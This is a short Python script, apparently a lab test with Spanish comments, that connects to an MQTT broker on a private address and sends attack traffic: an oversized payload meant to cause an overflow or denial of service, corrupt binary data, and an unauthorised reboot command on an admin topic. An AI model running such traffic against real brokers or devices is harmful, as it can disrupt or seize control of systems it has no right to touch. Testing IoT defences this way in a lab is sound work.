import time
import paho.mqtt.client as mqtt

BROKER = "192.168.100.10"
PORT = 1883

try:
    from paho.mqtt.enums import CallbackAPIVersion
    client = mqtt.Client(callback_api_version=CallbackAPIVersion.VERSION1)
except Exception:
    client = mqtt.Client()

print(f"Conectando al broker {BROKER} para inyeccion de trafico malformado...")
client.connect(BROKER, PORT, 60)

# Caso 1: Payload de tamano masivo (Buffer Overflow / DoS)
massive_payload = "A" * 50000
print("Enviando mensaje masivo a sensores/sala_servidores...")
client.publish("sensores/sala_servidores", massive_payload)
time.sleep(1)

# Caso 2: Payload no-JSON corrupto (Caracteres binarios)
binary_payload = b"\x00\xff\x00\x01\x02\x03\x04"
print("Enviando payload binario corrupto a sensores/sala_servidores...")
client.publish("sensores/sala_servidores", binary_payload)
time.sleep(1)

# Caso 3: Publicacion a topicos criticos/administrativos sin control de acceso
print("Enviando comando malicioso a topico administrativo...")
client.publish("admin/control/dispositivos", '{"action": "reboot", "device_id": "sensor_01"}')
time.sleep(1)

client.disconnect()
print("Envio de trafico anomalo finalizado.")
